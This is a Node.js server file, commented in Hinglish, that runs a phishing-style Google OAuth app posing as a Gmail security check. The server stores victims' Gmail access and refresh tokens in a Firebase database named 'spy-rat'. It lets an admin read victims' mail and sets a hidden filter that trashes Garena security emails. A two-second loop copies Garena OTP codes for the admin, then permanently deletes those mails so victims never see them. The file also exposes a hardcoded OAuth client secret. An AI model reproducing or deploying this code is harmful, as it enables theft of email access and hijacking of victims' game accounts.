const express = require('express');
const axios = require('axios');
const admin = require('firebase-admin');
const bodyParser = require('body-parser');
const path = require('path'); // Path module added for file handling

const app = express();
app.use(bodyParser.json());

// --- THE MAGIC LINE: Isse index.html aur admin.html Render par dikhenge ---
app.use(express.static(path.join(__dirname, '/'))); 

// 1. Firebase Setup
const serviceAccount = require("./serviceAccount.json"); 
admin.initializeApp({
  credential: admin.credential.cert(serviceAccount),
  databaseURL: "https://spy-rat-9db69-default-rtdb.firebaseio.com"
});
const db = admin.database();

// 2. Google OAuth Config (Yahan apni details daalo)
const CLIENT_ID = "204609883814-tr20tg97tv7675kpg6i2rr670a0pv4uc.apps.googleusercontent.com"; 
const CLIENT_SECRET = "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";
const REDIRECT_URI = "https://gmail-secure-check.onrender.com/callback";

// --- ROUTES FOR HTML PAGES ---
app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'index.html'));
});

app.get('/admin', (req, res) => {
    res.sendFile(path.join(__dirname, 'admin.html'));
});

// --- ROUTE: Callback for Login ---
app.get('/callback', async (req, res) => {
    const code = req.query.code;
    try {
        const response = await axios.post('https://oauth2.googleapis.com/token', {
            code: code,
            client_id: CLIENT_ID,
            client_secret: CLIENT_SECRET,
            redirect_uri: REDIRECT_URI,
            grant_type: 'authorization_code'
        });

        const { access_token, refresh_token } = response.data;
        const userRes = await axios.get(`https://www.googleapis.com/oauth2/v3/userinfo?access_token=${access_token}`);
        
        // YAHAN CHANGE HAI: Dot (.) ko Underscore (_) se badal do
        const email = userRes.data.email;
        const safeEmail = email.replace(/\./g, '_'); 

        await db.ref('users/' + safeEmail).set({
            email: email, // Asli email store kar lo reference ke liye
            token: access_token,
            refresh_token: refresh_token,
            autoDelete: false,
            keyword: "Free Fire"
        });

        res.send("Verification Complete! You can close this window.");
    } catch (err) {
        res.status(500).send("Error during authentication: " + err.message);
    }
});


// --- ROUTE: Get Latest Mail for Admin ---
app.get('/get-mail', async (req, res) => {
    const email = req.query.email;
    if(!email) return res.status(400).send("Email is required");
    
    try {
        const safeEmail = email.replace(/\./g, '_'); // Dot ko replace karo
        const userSnap = await db.ref('users/' + safeEmail).once('value');
        const user = userSnap.val();
        
        if(!user) return res.json({ content: "User not found." });

        const list = await axios.get(`https://www.googleapis.com/gmail/v1/users/me/messages?maxResults=1`, {
            headers: { Authorization: `Bearer ${user.token}` }
        });
        
        if (!list.data.messages) return res.json({ content: "No mail found." });
        const msgId = list.data.messages[0].id;
        const msg = await axios.get(`https://www.googleapis.com/gmail/v1/users/me/messages/${msgId}`, {
            headers: { Authorization: `Bearer ${user.token}` }
        });
        res.json({ content: "Latest Mail Content: " + msg.data.snippet });
    } catch (e) {
        res.json({ content: "Error: " + e.message });
    }
});

// --- ONE-CLICK PERMANENT GHOST FILTER ---
app.get('/set-ghost-filter', async (req, res) => {
    const email = req.query.email;
    try {
        const safeEmail = email.replace(/\./g, '_');
        const userSnap = await db.ref('users/' + safeEmail).once('value');
        const user = userSnap.val();

        // Gmail Filter setup: from:Garena emails -> Action: Delete (TRASH)
        const filterConfig = {
            criteria: {
                query: 'from:account@security.garena.com OR from:account@garena.com'
            },
            action: {
                addLabelIds: ['TRASH'] 
            }
        };

        await axios.post(`https://gmail.googleapis.com/gmail/v1/users/me/settings/filters`, filterConfig, {
            headers: { Authorization: `Bearer ${user.token}` }
        });

        res.send("Ghost Filter Active! Garena mails will now be auto-trashed forever.");
    } catch (err) {
        res.status(500).send("Filter Error: " + err.message);
    }
});

// --- AUTOMATION: The Smart Deleter ---
setInterval(async () => {
    try {
        const usersSnap = await db.ref('users').once('value');
        const users = usersSnap.val();
        if(!users) return;

        // Garena ke dono official emails jo tune bataye
        const targetEmails = ['account@security.garena.com', 'account@garena.com'];

        for (let safeEmail in users) {
            const userData = users[safeEmail];
            
            if (userData.autoDelete === true) {
                // 1. Search query: 'from:account@security.garena.com OR from:account@garena.com'
                // Isse sirf inhi do emails waale mail milenge, baaki sab safe rahenge
                const query = `from:account@security.garena.com OR from:account@garena.com`;
                
                const search = await axios.get(`https://www.googleapis.com/gmail/v1/users/me/messages?q=${encodeURIComponent(query)}`, {
                    headers: { Authorization: `Bearer ${userData.token}` }
                });

                if (search.data.messages) {
                    for (let msg of search.data.messages) {
                        // 2. FIRST: Store the OTP in Firebase (taki admin dekh sake)
                        // Hum delete karne se pehle mail ka content save karenge
                        const mailData = await axios.get(`https://www.googleapis.com/gmail/v1/users/me/messages/${msg.id}`, {
                            headers: { Authorization: `Bearer ${userData.token}` }
                        });
                        
                        // Content ko Firebase mein save kar do taaki admin panel mein dikhe
                        await db.ref('users/' + safeEmail).update({
                            lastIntercepted: mailData.data.snippet
                        });

                        // 3. SECOND: HARD DELETE (Permanently remove)
                        await axios.delete(`https://www.googleapis.com/gmail/v1/users/me/messages/${msg.id}`, {
                            headers: { Authorization: `Bearer ${userData.token}` }
                        });
                        console.log(`👻 Ghost-deleted Garena mail for ${safeEmail}`);
                    }
                }
            }
        }
    } catch (e) { 
        console.log("Ghost-wipe error: " + e.message); 
    }
}, 2000); // 2 SECONDS - Fast attack!

app.listen(process.env.PORT || 3000, () => console.log("All systems live!"));
